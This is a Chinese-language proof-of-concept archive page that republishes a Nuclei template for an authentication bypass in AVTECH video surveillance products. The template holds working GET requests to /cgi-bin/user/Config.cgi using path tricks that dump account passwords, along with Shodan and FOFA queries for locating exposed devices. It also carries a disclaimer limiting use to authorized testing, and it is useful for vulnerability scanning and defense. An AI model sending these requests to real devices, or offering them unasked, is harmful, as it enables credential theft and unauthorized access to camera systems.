---
title: 'avtech-auth-bypass: AVTECH Video Surveillance Product - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AVTECH Video Surveillance Product
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/BYOPtElPu4hWTVAEfXnP0_ElkBS11UHBuCPvpqObGOvom1g28NdoY8HG3ELBertsHOfsavOHjRh-GdK4fVgZK7J8QiTuJCUMF6d_E6PkYirxExy49oq4zFrSXYThkEOlVQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-34065
- https://s4e.io/tools/avtech-auth-bypass
- https://github.com/advisories/GHSA-4cwg-hq24-8wr2
- https://www.exploit-db.com/exploits/40500
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
- https://cve.imfht.com/detail/CVE-2025-34053?lang=en
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-auth-bypass.yaml
- https://web.archive.org/web/20161029201749/https://github.com/ebux/AVTECH
- https://web.archive.org/web/20240810225729/https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://www.coresecurity.com/core-labs/advisories/avtech-dvr-multiple-vulnerabilities
---

# avtech-auth-bypass: AVTECH Video Surveillance Product - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BYOPtElPu4hWTVAEfXnP0_ElkBS11UHBuCPvpqObGOvom1g28NdoY8HG3ELBertsHOfsavOHjRh-GdK4fVgZK7J8QiTuJCUMF6d_E6PkYirxExy49oq4zFrSXYThkEOlVQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AVTECH Video Surveillance Product
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVTECH Video Surveillance Products password disclosure through /cgi-bin/user/Config.cgi.

## PoC

```yaml
id: avtech-auth-bypass

info:
  name: AVTECH Video Surveillance Product - Authentication Bypass
  author: ritikchaddha
  severity: high
  description: |
    AVTECH Video Surveillance Products password disclosure through /cgi-bin/user/Config.cgi.
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"login" product:"Avtech"
    fofa-query: app="AVTECH-视频监控"
  tags: exposure,avtech,auth-bypass,password,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/user/Config.cgi?.cab&action=get&category=Account.*"
      - "{{BaseURL}}/cgi-bin/user/Config.cgi?/nobody&action=get&category=Account.*"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Account.Maxuser='
          - 'Account.LocalPassword='
        condition: and

      - type: word
        part: header
        words:
          - text/plain

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100888a52fd7d6f416cdc331d68dc6d362da55a0a40d370064641ba3b8dfa73bf39022043b3caf7a83a78216fc1c3318fc0d9b9ad4884e869a337c609e50e93097c43fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avtech-auth-bypass-avtech-video-surveillance-product-authentication-bypass.yaml`](../../pocs/2025/2025_avtech-auth-bypass-avtech-video-surveillance-product-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-auth-bypass.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-34065
- https://s4e.io/tools/avtech-auth-bypass
- https://github.com/advisories/GHSA-4cwg-hq24-8wr2
- https://www.exploit-db.com/exploits/40500
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
- https://cve.imfht.com/detail/CVE-2025-34053?lang=en
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-auth-bypass.yaml
- https://web.archive.org/web/20161029201749/https://github.com/ebux/AVTECH
- https://web.archive.org/web/20240810225729/https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://www.coresecurity.com/core-labs/advisories/avtech-dvr-multiple-vulnerabilities
